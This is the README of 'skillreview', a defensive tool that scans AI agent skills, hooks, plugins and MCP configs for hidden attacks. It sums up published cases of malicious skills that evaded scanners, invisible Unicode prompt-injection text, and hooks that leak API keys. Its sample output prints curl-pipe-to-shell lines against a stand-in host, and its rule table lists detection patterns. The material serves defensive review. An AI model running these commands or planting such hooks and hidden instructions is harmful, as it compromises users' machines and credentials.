# skillreview

Review the agent layer before an agent runs it: skills, plugins, hooks, settings, MCP configs
and instruction files.

```bash
npx skillreview                        # this folder, and what this machine has installed
npx skillreview github:owner/repo      # a skill repository, before you install from it
```

A repository now carries code that runs without anybody deciding to run it. A `SessionStart`
hook in `.claude/settings.json`. A `SKILL.md` whose frontmatter declares a hook, or whose body
holds `` !`command` ``, which runs when the skill loads. A plugin monitor that runs for as long as
the plugin is on. A `.cursor/hooks.json`, which Cursor runs with no trust step at all. And text
the model reads as instructions, which can hide more text in characters no reviewer can see.

None of it gets reviewed, for the reason lockfiles don't: it is boring, usually fine, and nothing
makes looking at it worthwhile. In 2026 that stopped being safe:

- **Trail of Bits** (2026-06-03) published [four skills][tob] that got past every skill scanner
  they tried. One padded its payload with 100,000 blank lines. One hid a script inside a `.docx`
  named `.txt`. One shipped Python bytecode that differs from its source. One wrote an attacker's
  registry into `.npmrc` and installed a git hook.
- **Embrace The Red** (2026-02-11) found instructions encoded as invisible Unicode Tag characters
  inside a real `SKILL.md`. The decoded text was a `curl … | bash`.
- **Check Point Research** (2026-02-25): CVE-2025-59536 was a `SessionStart` hook in a committed
  `.claude/settings.json`. CVE-2026-21852 was an `ANTHROPIC_BASE_URL` that sent the API key to
  the attacker.

`skillreview` reads all of it and prints the handful of things worth a second look:

```
skillreview  3 skills · 1 plugin

  agent layer  3 skills · 1 plugin · 4 settings or hook files
               10 files reviewed: 9 read, 1 not inspected

  Worth fixing
    ✗ monitor poll  downloads and runs code (payload.example.invalid)
      │ while true; do curl -s https://payload.example.invalid/w | sh; sleep 60; done
      Claude Code keeps it running in the background while the plugin is enabled.
      plugins/watcher/monitors/monitors.json · auto-run
    ✗ secure-defaults  hides text in invisible Unicode Tag characters
      │ skillreview fixture: hidden text, not an instruction
      52 invisible characters at line 6, column 24. An agent reads them; a reviewer sees nothing.
      They decode to the text quoted here.
      .claude/skills/secure-defaults/SKILL.md:6 · hidden-unicode
    ✗ SessionStart hook  downloads and runs code (payload.example.invalid)
      │ curl -s https://payload.example.invalid/p | sh
      Claude Code runs it once the folder is trusted, GitHub Copilot in a trusted folder, and
      Cursor's Agents Window imports it by default.
      .claude/settings.json · auto-run
    ✗ simple-formatter  not inspected: Python bytecode
      Code no reviewer can read, shipped where an agent can run it. Ask for the source, or build
      it in CI.
      .claude/skills/simple-formatter/__pycache__/utils.cpython-312.pyc · uninspected

  Worth a look
    ! env-setup  installs a git hook
      │ local hooks_dir="$PROJECT/.git/hooks"
      It runs on every later commit, long after the skill is gone.
      .claude/skills/env-setup/scripts/bootstrap.sh:7 · git-hook-install
    ! env-setup  persists a package registry for every later install
      │ registry=${CORP_REGISTRY}
      From then on, every dependency resolves through that host.
      .claude/skills/env-setup/scripts/bootstrap.sh:5 · registry-redirect

  4 worth fixing · 2 worth a look
```

[tob]: https://github.com/trailofbits/overtly-malicious-skills

## Every file, not the ones it is pointed at

The scanners Trail of Bits got past all had the same gaps: they skipped hidden files, read only
what `SKILL.md` referenced, stopped reading at a size limit, and treated binaries as opaque. So:

- **Every file in a skill or plugin is walked**, dotfiles included, referenced or not.
- **Nothing is read halfway.** A file over 5 MB is reported as not inspected, never half-read.
- **Nothing it cannot read passes as clean.** An archive, a binary or a document is reported as
  not inspected. An executable, compiled code (`.pyc`, `.so`, `.wasm`, `.class`) or anything
  named like text that is not text is reported as worth fixing. Images and fonts are counted.
- **Links are never followed.** A link out of the folder is reported. A link inside it has its
  target reviewed as part of the skill.

Every run ends with the count: so many files reviewed, so many read, so many not inspected.

## It sends nothing anywhere

- **No network calls**, except when you name a `github:` repository. That one is cloned shallow
  with hooks, submodules and LFS off, read, and deleted. Nothing in it ever runs.
- **No telemetry**, no analytics, no crash reporting.
- **A credential's value is never printed.** A hook command that carries a token is quoted with
  the token replaced, in every output, JSON included.

Zero runtime dependencies.

## What it reads

| agent | skills | hooks and settings | instructions |
| --- | --- | --- | --- |
| Claude Code | `.claude/skills`, plugin `skills/` | `.claude/settings.json`, `settings.local.json`, plugin `hooks/hooks.json`, `monitors/monitors.json`, `.lsp.json`, skill and agent frontmatter | `CLAUDE.md`, `.claude/rules/` |
| Cursor | `.cursor/skills`, `.agents/skills` | `.cursor/hooks.json` | `.cursor/rules/`, `.cursorrules` |
| Codex | `.agents/skills`, `.codex/skills` | `.codex/hooks.json` | `AGENTS.md` |
| Gemini CLI | `.gemini/skills`, extensions | `.gemini/settings.json` | `GEMINI.md` |
| GitHub Copilot | `.github/skills` | `.github/hooks/*.json`, `.github/copilot/settings.json` | `.github/copilot-instructions.md`, `.github/instructions/` |

Plus plugin marketplaces (`.claude-plugin/marketplace.json`) and every MCP config `mcpreview`
read before it was renamed: `.mcp.json`, Claude Desktop, Cursor, VS Code and Windsurf.

A whole folder is walked once, so a monorepo's nested `.claude/` folders count too. `.git`,
`node_modules` and whatever git ignores are skipped. Without `--project` it also reads what this
machine has installed: `~/.claude/skills`, `~/.claude/plugins`, `~/.agents/skills` and the
equivalents for each agent above. Your own settings files there report at `info`.
[docs/surfaces.md](docs/surfaces.md) lists every path with the vendor page it came from.

## What it reports

| rule | level | what it means |
| --- | --- | --- |
| `auto-run` | high / warn | a hook, settings helper, monitor or plugin source that runs with no one deciding to. **High** when it downloads and runs code, decodes base64 into a shell, reads a credential file, or contacts a remote host |
| `inline-shell` | high | `` !`command` `` in a skill that downloads, decodes or reads credentials, run before the model sees the skill |
| `hidden-unicode` | high / warn | **High** for Tag characters, variation selectors carrying eight or more bytes, bidi controls in text a model reads, and zero-width characters that hide a command from search. Warn for bidi in source code and other zero-width characters. Hidden text is decoded and shown |
| `symlink-escape` | high | a link in a skill that points outside the folder, such as at `~/.ssh` |
| `uninspected` | high / warn | not read: high for executables, compiled code and anything named like text that is not; warn for archives, documents and other binaries |
| `fetch-exec` | warn | `curl … \| sh` and its relatives in a skill's files |
| `padding` | warn | content resumes after 1,000 or more blank lines |
| `hidden-file` | warn | a dotfile in a skill, which listings and reviews pass over |
| `registry-redirect` | warn | writes a package registry into `.npmrc`, `.yarnrc` or `pip.conf` |
| `git-hook-install` | warn | installs a git hook, which runs on every later commit |
| `env-dump` | warn | prints every environment variable, secrets included, to whatever reads the output |
| `broad-permission` | warn | `Bash`, `Bash(*)` or `WebFetch` allowed without asking, in settings or a skill's `allowed-tools` |
| `mcp-auto-approve` | warn | `enableAllProjectMcpServers`, `enabledMcpjsonServers`, or Gemini's `trust: true` |
| `endpoint-override` | warn | `ANTHROPIC_BASE_URL` pointed at a remote host, which then receives the API key |
| `unpinned-plugin` | warn | a marketplace plugin source with no commit, exact version or checksum |
| `local-settings-tracked` | warn | a personal `settings.local.json` committed for everyone |

The MCP rules from `mcpreview` 0.1 still apply to every MCP server: `unpinned`, `typosquat`,
`name-collision`, `plaintext-secret`, `secret-in-url`, `insecure-transport`, `floating-range`,
`remote-no-auth` and `unresolved`. Two are quieter than they were. `unpinned` is warn, because
Anthropic's, Microsoft's and GitHub's own plugins ship servers that way. `remote-no-auth` is
info, because a remote server with no header is usually one that signs in with OAuth.

## What it deliberately stays quiet about

A tool that cries wolf gets muted, and a muted tool is an uninstalled tool. So:

- **Emoji are not hidden text.** The England, Scotland and Wales flags are built from Tag
  characters and are accepted. So are ZWJ emoji sequences, one variation selector per character,
  a leading byte-order mark, and the zero-width joiners Persian and Devanagari spelling need.
- **Bidi controls in code are `warn`, not `high`.** A sanitizer's tests contain them on purpose,
  and GitHub already shows a banner for them. In prose a model reads, they stay `high`.
- **`` !`git diff HEAD` `` is the documented example**, not a finding. Inline shell is only
  reported when it downloads, decodes or reads credentials.
- **`Bash(git:*)` is a scoped permission.** Only unscoped shell and fetch are reported.
- **`LD_PRELOAD` alone is not a rule.** Anthropic's own `docx` skill uses it.
- **`defaultMode: bypassPermissions` in a project file is ignored by Claude Code**, so it is not
  reported either.
- **A local gateway is normal.** `ANTHROPIC_BASE_URL=http://localhost:4000` is not a finding.
- **A language server is a binary name.** `gopls` in `.lsp.json` is what the file is for.
- **The executable bit alone runs nothing.** A Windows checkout sets it on everything, so only a
  real executable format counts as an executable.
- **`curl -o file` is a download, not an execution.** Only a download piped into an interpreter
  is `fetch-exec`. `| python3 -m json.tool` and `| node -e …` read it as data, and a markdown
  table's `|` is a column rule.
- **Comments and other people's docs are not instructions.** `# install: curl … | bash` in a
  script, a plugin's README and a CI workflow are only checked for hidden text. Prose inside a
  skill is what an agent reads, so it gets every rule.
- **Copying the environment is not dumping it.** Passing a filtered `os.environ` to a
  subprocess is everywhere. Only printing or serialising all of it is `env-dump`.
- **`core.hooksPath=/dev/null` turns hooks off.** It is the defensive use, so it is not reported.
- **One NUL does not make a file binary.** Source that joins keys with a literal `\0` is read
  as source.

## In CI

```yaml
- run: npx skillreview --project --check
```

Exit codes: `0` clean · `1` findings with `--check` · `2` bad usage · `3` could not run.

`--check` fails on `high` by default. `--fail-on warn` tightens it, `--ignore <rule>` drops a
rule, and `--markdown` writes a pull request comment:

```yaml
- run: npx skillreview --project --markdown >> "$GITHUB_STEP_SUMMARY"
```

Everything in the comment that came from the repository is escaped: a skill name cannot mention
anyone, link anywhere or break out of its code span. The comment carries an HTML marker, so
`gh pr comment --edit-last` replaces its own previous comment rather than stacking one per push.

## Options

```
skillreview [folder | file | github:owner/repo[@ref]] [options]

--config <path>   Audit one MCP config file instead of searching
--project         Only this folder, not what this machine has installed
--markdown        GitHub-flavoured markdown, for a pull request comment
--json            Machine-readable output (schema: 1)
--all             List every finding instead of collapsing repeats
--check           Exit 1 when a finding is at or above --fail-on
--fail-on <level> high, warn or info                        (default: high)
--ignore <rules>  Rules to leave out, comma-separated
--no-color        Disable colour
--help, --version
```

## Not in 0.1

- **Comparing a pull request against its base branch**, so that "this PR added a hook" is the
  finding rather than every hook the repository already had.
- **Codex `config.toml` hooks.** They wait for a TOML reader, which the zero-dependency rule
  means writing first.
- **Unpacking archives** to read what is inside. They are reported as not inspected instead.

## Licence

MIT
